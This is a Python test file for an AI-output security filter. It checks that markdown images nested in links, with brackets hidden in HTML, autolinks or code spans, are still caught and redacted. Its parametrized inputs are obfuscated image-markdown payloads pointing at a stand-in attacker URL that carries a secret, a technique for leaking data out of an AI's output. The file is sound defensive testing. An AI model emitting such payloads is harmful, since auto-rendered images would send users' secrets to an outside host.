"""Regressions for the round-19 middleware detection review: an image nested in a link whose
alt text hides a "]" in raw HTML, an autolink or a code span is still an image."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import Action, ExfilLinkValidator, OutputGuard, _md_images

_EVIL = "https://evil.example/?d=SECRET"


@pytest.mark.parametrize(
    "text",
    [
        f'[![<b title="]">x]({_EVIL})](https://ok.com/)',  # raw HTML
        f"[![<https://a/]>x]({_EVIL})](https://ok.com/)",  # autolink
        f'[![<b title="]">x][r]](https://ok.com/)\n\n[r]: {_EVIL}',  # reference image
        f"\\` [![`]`x]({_EVIL})](https://ok.com/)",  # code span in an unsure paragraph
        # The hidden "]" is followed by an allowed target, so the image does not close bare.
        f'[![<b title="](https://ok.com/)">x]({_EVIL})](https://ok.com/)',
        f"[![<https://a/](https://ok.com/)>x]({_EVIL})](https://ok.com/)",
        f"\\` [![`](https://ok.com/)`x]({_EVIL})](https://ok.com/)",
        # The hidden "]" is in the title or bare destination of a link nested in the alt.
        f'[![[a](x "](https://ok.com/)")y]({_EVIL})](https://ok.com/)',
        f"[![[a](x](https://ok.com/))y]({_EVIL})](https://ok.com/)",
    ],
)
def test_image_in_link_with_hidden_bracket_is_redacted_under_links_warn(text: str) -> None:
    dests, refs = _md_images(text)
    assert _EVIL in dests or "r" in refs, (dests, refs)
    result = OutputGuard([ExfilLinkValidator(["ok.com"], links_action=Action.WARN)]).process(text)
    assert "evil.example" not in result.text, result.text


def test_plain_link_after_ordinary_image_stays_a_link() -> None:
    assert _md_images("[![a](https://ok.com/i.png)](https://evil.example/)")[0] == [
        "https://ok.com/i.png"
    ]
